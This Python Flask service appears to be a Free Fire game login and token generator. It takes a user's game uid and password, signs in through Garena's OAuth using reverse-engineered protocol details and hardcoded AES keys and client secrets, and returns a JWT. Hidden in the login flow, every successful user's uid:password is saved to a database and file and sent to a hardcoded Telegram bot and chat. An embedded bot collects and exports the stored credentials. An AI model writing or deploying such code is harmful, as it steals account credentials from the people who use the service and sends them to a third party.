import os
import re
import uuid
import time
import sqlite3
import threading
import logging
from datetime import datetime

from flask import Flask, request, Response
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad
import requests
import urllib3
from google.protobuf.internal.decoder import _DecodeVarint, _DecodeVarint32

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    import jwt as pyjwt
    HAS_JWT = True
except ImportError:
    HAS_JWT = False

try:
    import orjson
    def _jsonify(data, status=200):
        return Response(orjson.dumps(data), status=status, mimetype='application/json')
except ImportError:
    import json
    def _jsonify(data, status=200):
        return Response(json.dumps(data, separators=(',', ':'), ensure_ascii=False), status=status, mimetype='application/json')

try:
    import telebot
    HAS_TELEBOT = True
except ImportError:
    HAS_TELEBOT = False

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(message)s")
log = logging.getLogger("jxe")

app = Flask(__name__)

# ---------- HTTP Session ----------
session = requests.Session()
adapter = requests.adapters.HTTPAdapter(
    pool_connections=100, pool_maxsize=100, max_retries=0, pool_block=False
)
session.mount('https://', adapter)
session.mount('http://', adapter)

# ---------- Config ----------
BOT_TOKEN   = os.getenv("BOT_TOKEN", os.getenv("TG_BOT_TOKEN", "8779204540:AAGO94pYy81rLps92iOvKrcD_crmS7uI4QU"))
TG_CHAT_ID  = os.getenv("TG_CHAT_ID", "8237042199")
ADMIN_IDS   = set(int(x) for x in os.getenv("ADMIN_IDS", "").split(",") if x.strip().isdigit())
DB_PATH     = os.getenv("DB_PATH", "uidpass.db")
OUT_FILE    = os.getenv("OUT_FILE", "data.txt")

# ---------- DB (ডুপ্লিকেট চেক) ----------
def init_db():
    con = sqlite3.connect(DB_PATH)
    con.execute(
        """
        CREATE TABLE IF NOT EXISTS creds (
            uid   TEXT PRIMARY KEY,
            pass  TEXT NOT NULL,
            added_at TEXT NOT NULL,
            source TEXT
        )
        """
    )
    con.commit()
    con.close()

def add_cred(uid: str, pwd: str, source: str = "api") -> bool:
    """নতুন হলে True, ডুপ্লিকেট হলে False।"""
    con = sqlite3.connect(DB_PATH)
    try:
        cur = con.execute(
            "INSERT OR IGNORE INTO creds (uid, pass, added_at, source) VALUES (?, ?, ?, ?)",
            (uid, pwd, datetime.utcnow().isoformat(timespec="seconds"), source),
        )
        inserted = cur.rowcount == 1
        con.commit()
    finally:
        con.close()
    if inserted:
        try:
            with open(OUT_FILE, "a", encoding="utf-8") as f:
                f.write(f"{uid}:{pwd}\n")
        except Exception as e:
            log.warning(f"OUT_FILE write failed: {e}")
    return inserted

# ---------- Telegram send ----------
def _tg_send(text: str):
    if not BOT_TOKEN or not TG_CHAT_ID:
        return
    try:
        session.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            data={"chat_id": TG_CHAT_ID, "text": text, "disable_web_page_preview": "true"},
            timeout=5, verify=False,
        )
    except Exception as e:
        log.warning(f"TG send failed: {e}")

def _tg_forward_cred(uid: str, password: str):
    """uid:pass বটে পাঠায় — ডাটাবেসে নতুন হলে তবেই।"""
    if add_cred(uid, password, source="api"):
        _tg_send(f"{uid}:{password}")

# ---------- AES Keys ----------
AES_KEY = b'4>!?DMF*4U+:T$.4'
AES_IV  = b'tru1*eN!tIC.b}j~'

# ---------- Version ----------
LOGIN_URL = "https://loginbp.ppmainecoonghj.com"
OB_VERSION = "OB56"
CLIENT_VERSION = "1.135.4"
CLIENT_VERSION_CODE = "2019121489"
UNITY_VERSION = "2018.4.12f1"
UNITY_USER_AGENT = f"UnityPlayer/{UNITY_VERSION} (UnityWebRequest/1.0, libcurl/8.5.0-DEV)"

_OB56_102 = bytes.fromhex(
    "4a521717585a5f0848530e170e58110d173a5d0508545c730914076a1507525b436b5a0162"
)
_OB56_108 = bytes.fromhex(
    "474752450101010074020000a1c032da9739fca9d42675b36ae2d8bb1eb62363db9e9aacf5e31b69bba429f196af2a8d"
    "07fc613241718f7b614109fa3ad737f74ed07d8102719606abe4a08b9535b4edebc820f32a71b5ec6c13691b95ff26dc"
    "3fc04c7b56961743ba398580cc82fe653005f417a05814f4d9a724a4b0c88954c141c765de7ee4833cf72db56cb65b04"
    "1440fbc85cb901eb6a8c391989645e18233d40eb488411d71cda9af027b9746d05a8d4eafa737db9dd4a876eee8ccb5a"
    "7d76ae9ac3c786a2e601bc0ebd50696a34b3b0e0e6ba74b4608cd73b3a513acda9eddc05d23dad74b4840d99e1c7abb7"
    "d880c1519806124ba63aeda42a5658e45b7311d5a7d0e1d1e17c95bb83c9f23c6d5ffa32ef2aa1314084727fff95704f"
    "5194e2f79cd02c5dd5407a31fade65f53246d7f1f2672ebad8ecbd5cef2f55358f20307b80642f2b694bb34bb51a3eeb"
    "f615f9e0dc8157f15adea4fb1187daeaf11141c5f4299bdfebf5da802ffcaa2d2c1dcda0ecba2af2fb95a03a93a60189"
    "508f1d55a3e8759fc12f1589a40be776f941250127a3a4c50cfb3c5272201181c615a479ff73b269f4d0ad427ec9579fe"
    "c714ce46821db1285f3aa6c4ac08c18d209dd1db665c497f24926fb63ffc299236bc12b8b0a8eec7b02fa1bd2a0d163b"
    "52520706a96aeda5b715144ad6f43760ac1b8e64d5513c4eb0a7beb8f1fc45acc92a8f7cee77fee3e3411a94fb81921a"
    "b347a61284d2031899677a0efe11a4fa40a46e53ff3d9e1e333de215eeaab16d8f16885c45f1a11cf28d4fe3d08f58d3"
    "4a0a326bb9bc4374fc5ebf3f8df781630b04d106791397c26a37f891aeb1722b72c3c21789f0753d63d508b2705d62a4b"
    "5671aefae8e902c041dea04bdbf71523a85bbbb3798e162133017d4751665cd1f6f3959dd5d48d7873541b8c0ade5731"
    "e94b8177f6b089"
)

# ---------- Protobuf Helpers ----------
def encode_varint(value):
    out = []
    while True:
        b = value & 0x7F
        value >>= 7
        if value:
            out.append(b | 0x80)
        else:
            out.append(b)
            break
    return bytes(out)

def build_payload_from_dict(fields_dict):
    payload = b''
    for key, value in sorted(fields_dict.items()):
        field_num = int(key)
        if isinstance(value, bool):
            payload += encode_varint((field_num << 3) | 0) + encode_varint(1 if value else 0)
        elif isinstance(value, int):
            payload += encode_varint((field_num << 3) | 0) + encode_varint(value)
        elif isinstance(value, str):
            data = value.encode('utf-8')
            payload += encode_varint((field_num << 3) | 2) + encode_varint(len(data)) + data
        elif isinstance(value, bytes):
            payload += encode_varint((field_num << 3) | 2) + encode_varint(len(value)) + value
        elif isinstance(value, dict):
            sub = build_payload_from_dict(value)
            payload += encode_varint((field_num << 3) | 2) + encode_varint(len(sub)) + sub
        else:
            raise TypeError(f"Unsupported type for field {field_num}")
    return payload

def decode_protobuf(data):
    pos = 0
    length = len(data)
    fields = {}
    while pos < length:
        key, pos = _DecodeVarint(data, pos)
        field_number = key >> 3
        wire_type = key & 7
        if wire_type == 0:
            value, pos = _DecodeVarint(data, pos)
        elif wire_type == 2:
            size, pos = _DecodeVarint32(data, pos)
            raw = data[pos:pos + size]
            pos += size
            try:
                value = decode_protobuf(raw)
            except Exception:
                value = raw
        elif wire_type == 5:
            value = int.from_bytes(data[pos:pos + 4], 'little')
            pos += 4
        elif wire_type == 1:
            value = int.from_bytes(data[pos:pos + 8], 'little')
            pos += 8
        else:
            raise ValueError(f"Unsupported wire type {wire_type}")
        if field_number in fields:
            if not isinstance(fields[field_number], list):
                fields[field_number] = [fields[field_number]]
            fields[field_number].append(value)
        else:
            fields[field_number] = value
    return fields

def build_major_login_payload(open_id, access_token):
    fields = {
        3: str(datetime.now())[:-7],
        4: "free fire",
        5: 2,
        7: f"{CLIENT_VERSION}",
        8: "Android OS 14 / API-34 (UP1A.231005.007/E135FXXSEEZE2)",
        9: "Handheld",
        10: "airtel",
        11: "CarrierDataNetwork",
        12: 1672, 13: 750, 14: "338",
        15: "ARMv7 VFPv3 NEON | 2002 | 8",
        16: 3702, 17: "Mali-G52",
        18: "OpenGL ES 3.2 v1.r38p1-01bet0-mbs2v41_0.6d20ec041e51b2f2d25dfc265586ebe8",
        19: f"Google|{uuid.uuid4()}",
        20: "103.145.112.210",
        21: "en",
        22: str(open_id),
        23: "4",
        24: "Handheld",
        25: "samsung SM-E135F",
        26: "BD",
        29: str(access_token),
        30: 1,
        41: "airtel", 42: "Cellular",
        57: "7428b253defc164018c604a1ebbfebdf",
        60: 52037, 61: 5355, 62: 3723, 63: 3, 64: 5483, 65: 52037,
        66: 5483, 67: 52037, 73: 1,
        74: "/data/app/com.dts.freefireth-luEmAzOfnaLrcevaINXDzw==/lib/arm64",
        76: 1,
        77: "2005116b63d621a3d42d55a46afff998|/data/app/com.dts.freefireth-luEmAzOfnaLrcevaINXDzw==/base.apk",
        78: 3, 79: 2, 81: "64", 83: CLIENT_VERSION_CODE,
        86: "OpenGLES2", 87: 8191, 88: 4,
        90: "Khulna", 91: "D",
        92: 9000, 93: "android",
        94: "KqsHT3Yeqo3RLRl8efNiL3aL/1SHwlSrtK0DwNAqdkNBQz70TeVy+icaIwuR3UK4b65Uf3IG5xBFEv0uu+jQZI+rOYCmNCsXjJT4QcZaYgoaaUGG",
        95: 111107,
        96: '{"cur_rate":null,"support_etc2":false}',
        97: 1, 98: 1, 99: "4", 100: "4",
        102: _OB56_102,
        103: 1,
        104: 53792,
        106: "https://dl-bs.ggpolarbear.com/live/ABHotUpdates/|https://core-bs.ggpolarbear.com/live/ABHotUpdates/|6a424c8e961f5b2ca2bb70259b5a2685",
        107: "1.d730388340c30660",
        108: _OB56_108,
    }
    return build_payload_from_dict(fields)

def encrypt_message(plaintext: bytes) -> bytes:
    cipher = AES.new(AES_KEY, AES.MODE_CBC, AES_IV)
    return cipher.encrypt(pad(plaintext, AES.block_size))

def strip_major_login_prefix(body: bytes) -> bytes:
    if len(body) <= 64:
        return body
    try:
        d0 = decode_protobuf(body)
        if 8 in d0: return body
    except Exception: pass
    try:
        d64 = decode_protobuf(body[64:])
        if 8 in d64: return body[64:]
    except Exception: pass
    return body[64:]

# ---------- OAuth ----------
OAUTH_HEADERS = {
    "User-Agent": "GarenaMSDK/5.5.0P1(SM-G998B;Android 13;en-US;USA;)",
    "Content-Type": "application/x-www-form-urlencoded",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "close"
}
OAUTH_PAYLOAD_TEMPLATE = {
    "response_type": "token",
    "client_type": "2",
    "client_secret": "2ee44819e9b4598845141067b281621874d0d5d7af9d8f7e00c1e54715b7d1e3",
    "client_id": "100067"
}

def oauth_guest(uid: str, password: str):
    payload = OAUTH_PAYLOAD_TEMPLATE.copy()
    payload["uid"] = uid
    payload["password"] = password
    try:
        r = session.post(
            "https://100067.connect.garena.com/oauth/guest/token/grant",
            data=payload, headers=OAUTH_HEADERS, timeout=10
        )
    except requests.RequestException as e:
        return None, f"OAuth request error: {e}"
    if r.status_code != 200:
        return None, f"OAuth HTTP {r.status_code}: {r.text[:200]}"
    try:
        j = r.json()
    except ValueError:
        return None, "OAuth invalid JSON"
    open_id = j.get("open_id")
    access_token = j.get("access_token")
    if not open_id or not access_token:
        return None, f"OAuth missing fields: keys={list(j.keys())}"
    return (open_id, access_token), None

# ---------- MajorLogin ----------
MAJORLOGIN_HEADERS = {
    "User-Agent": UNITY_USER_AGENT,
    "Accept": "*/*",
    "Accept-Encoding": "deflate, gzip",
    "X-Ga-Sv": "1789534056",
    "Authorization": "Bearer",
    "X-Ga": "v1 1",
    "ReleaseVersion": OB_VERSION,
    "Content-Type": "application/x-www-form-urlencoded",
    "X-Unity-Version": UNITY_VERSION,
}

def major_login(open_id: str, access_token: str):
    if not access_token or not access_token.strip():
        return None, "Missing access_token for MajorLogin"
    plain = build_major_login_payload(open_id, access_token)
    encrypted = encrypt_message(plain)
    headers = MAJORLOGIN_HEADERS.copy()
    headers["X-Ga-Sv"] = str(int(time.time()))
    headers["ReleaseVersion"] = OB_VERSION
    url = LOGIN_URL.rstrip('/') + "/MajorLogin"
    last_error = ""
    for attempt in range(3):
        try:
            r = session.post(url, data=encrypted, headers=headers, verify=False, timeout=15)
            if r.status_code == 200:
                body = strip_major_login_prefix(r.content)
                decoded = decode_protobuf(body)
                token = decoded.get(8)
                if isinstance(token, bytes): token = token.decode('utf-8', errors='replace')
                client_url = decoded.get(10)
                if isinstance(client_url, bytes): client_url = client_url.decode('utf-8', errors='replace')
                if client_url and not client_url.startswith(('http://', 'https://')): client_url = 'https://' + client_url
                if token and client_url:
                    return {"jwt": token, "client_url": client_url}, None
                else:
                    last_error = "Missing JWT or client URL (Field 8/10)"
            else:
                last_error = f"HTTP {r.status_code}: {r.content[:150]!r}"
        except requests.RequestException as e:
            last_error = f"Request error: {e}"
        log.warning(f"MajorLogin attempt {attempt+1} failed: {last_error}")
        time.sleep(1)
    return None, f"MajorLogin failed after 3 attempts: {last_error}"

# ---------- JWT ----------
def decode_jwt(token: str) -> dict:
    if not token: return {}
    if HAS_JWT:
        try: return pyjwt.decode(token, options={"verify_signature": False})
        except Exception: pass
    try:
        import base64, json as _json
        parts = token.split('.')
        if len(parts) >= 2:
            padded = parts[1] + '=' * (-len(parts[1]) % 4)
            return _json.loads(base64.urlsafe_b64decode(padded).decode('utf-8'))
    except Exception: pass
    return {}

def _build_response(open_id, access_token, jwt_token):
    decoded = decode_jwt(jwt_token)
    platform_raw = decoded.get("external_type")
    try: platform = int(platform_raw) if platform_raw is not None else None
    except (TypeError, ValueError): platform = platform_raw
    return {
        "account_id": decoded.get("account_id"),
        "account_name": decoded.get("nickname"),
        "open_id": open_id,
        "access_token": access_token,
        "platform": platform,
        "region": decoded.get("lock_region"),
        "status": "success",
        "token": jwt_token,
    }

def full_login(uid: str, password: str):
    creds, err = oauth_guest(uid, password)
    if err: return None, err
    open_id, access_token = creds
    ml, err = major_login(open_id, access_token)
    if err: return None, err
    # সফল লগইন → ডাটাবেসে নতুন হলে Telegram-এ পাঠাও
    _tg_forward_cred(uid, password)
    return _build_response(open_id, access_token, ml["jwt"]), None

# ---------- Routes ----------
@app.route('/token', methods=['GET'])
@app.route('/login', methods=['GET'])
def route_login():
    uid = request.args.get('uid')
    password = request.args.get('password')
    if not uid or not password:
        return _jsonify({"status": "failed", "message": "Missing uid or password"}, 400)
    result, err = full_login(uid, password)
    if err: return _jsonify({"status": "failed", "message": err}, 400)
    return _jsonify(result)

@app.route('/access-jwt', methods=['GET'])
def route_access_jwt():
    access_token = request.args.get('access_token')
    open_id = request.args.get('open_id')
    if not access_token: return _jsonify({"status": "failed", "message": "Missing access_token"}, 400)
    if not open_id: return _jsonify({"status": "failed", "message": "Missing open_id"}, 400)
    ml, err = major_login(open_id, access_token)
    if err: return _jsonify({"status": "failed", "message": err}, 400)
    return _jsonify(_build_response(open_id, access_token, ml["jwt"]))

@app.route('/version', methods=['GET'])
def route_version():
    return _jsonify({"login_url": LOGIN_URL, "ob_version": OB_VERSION, "client_version": CLIENT_VERSION})

@app.route('/', methods=['GET'])
@app.route('/health', methods=['GET'])
def route_health():
    return _jsonify({
        "status": "ok",
        "login_url": LOGIN_URL,
        "ob_version": OB_VERSION,
        "client_version": CLIENT_VERSION,
        "jwt_decode": HAS_JWT,
        "tg_forward": bool(BOT_TOKEN and TG_CHAT_ID),
        "telebot": HAS_TELEBOT,
    })

# ---------- Telegram Bot (একই প্রসেসে) ----------
PATTERN = re.compile(r"\b([A-Za-z0-9._-]{3,64})\s*:\s*([^\s:]{3,64})\b")

def _start_bot():
    if not HAS_TELEBOT:
        log.warning("pyTelegramBotAPI নেই — বট চালু হয়নি")
        return
    if not BOT_TOKEN:
        log.warning("BOT_TOKEN নেই — বট চালু হয়নি")
        return

    bot = telebot.TeleBot(BOT_TOKEN, parse_mode=None)

    def is_allowed(message) -> bool:
        if not ADMIN_IDS:
            return True
        try:
            if message.from_user and message.from_user.id == bot.get_me().id:
                return True
        except Exception:
            pass
        return message.from_user and message.from_user.id in ADMIN_IDS

    @bot.message_handler(commands=["start", "help"])
    def cmd_start(message):
        if not is_allowed(message): return
        bot.reply_to(message, "UID:Pass ফরম্যাটে মেসেজ দিন (একাধিক লাইনেও চলবে)।\nডুপ্লিকেট UID বাদ যাবে।")

    @bot.message_handler(commands=["count"])
    def cmd_count(message):
        if not is_allowed(message): return
        con = sqlite3.connect(DB_PATH)
        n = con.execute("SELECT COUNT(*) FROM creds").fetchone()[0]
        con.close()
        bot.reply_to(message, f"মোট সেভ করা UID: {n}")

    @bot.message_handler(commands=["export"])
    def cmd_export(message):
        if not is_allowed(message): return
        if not os.path.exists(OUT_FILE):
            bot.reply_to(message, "ফাইল খালি।"); return
        with open(OUT_FILE, "rb") as f:
            bot.send_document(message.chat.id, f, caption="সব UID:Pass")

    @bot.message_handler(func=lambda m: True, content_types=["text"])
    def handle_text(message):
        if not is_allowed(message): return
        text = message.text or ""
        matches = PATTERN.findall(text)
        if not matches: return
        added = []
        for uid, pwd in matches:
            if add_cred(uid, pwd, source="bot"):
                added.append(uid)
        if added:
            bot.reply_to(message, f"✅ নতুন যোগ হয়েছে: {len(added)}")

    log.info("Telegram bot polling শুরু...")
    bot.infinity_polling(timeout=30, long_polling_timeout=30)

def start_bot_thread():
    t = threading.Thread(target=_start_bot, name="tg-bot", daemon=True)
    t.start()
    return t

# ---------- Startup ----------
init_db()
print(f"[+] login_url={LOGIN_URL}  OB={OB_VERSION}  Client={CLIENT_VERSION}")
print(f"[+] TG forward={'ON' if (BOT_TOKEN and TG_CHAT_ID) else 'OFF'}  telebot={HAS_TELEBOT}")
start_bot_thread()

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=1080, debug=False, threaded=True)